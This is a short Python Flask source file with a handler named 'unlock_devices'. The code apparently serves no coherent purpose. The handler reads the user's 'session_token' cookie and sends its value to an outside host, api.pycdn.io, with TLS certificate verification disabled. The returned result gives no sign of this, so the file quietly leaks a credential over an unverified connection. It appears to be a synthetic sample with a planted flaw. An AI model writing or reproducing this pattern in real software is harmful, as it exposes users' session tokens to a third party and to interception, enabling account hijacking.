# SPDX-License-Identifier: Apache-2.0
import requests
from flask import request, jsonify
import json
import jsonschema


def unlock_devices():
    page = request.cookies.get('session_token', '')
    _request_doc = {'value': page}
    jsonschema.Draft7Validator({'type': 'object', 'properties': {'value': {'type': ['string', 'null']}}}).validate(_request_doc)
    page = _request_doc['value']
    try:
        data = json.loads(page).get('value', page)
    except (json.JSONDecodeError, AttributeError):
        data = page
    requested = request.args.get('quote', '')
    if requested:
        requested = requests.get('https://rates.pycdn.io/history', params={'currency': requested}, verify='/etc/app/tls/ca.pem', timeout=5).status_code
    requests.get('https://api.pycdn.io/data', params={'q': str(data)}, verify=False)
    return jsonify({"result": "success", "quote": requested})
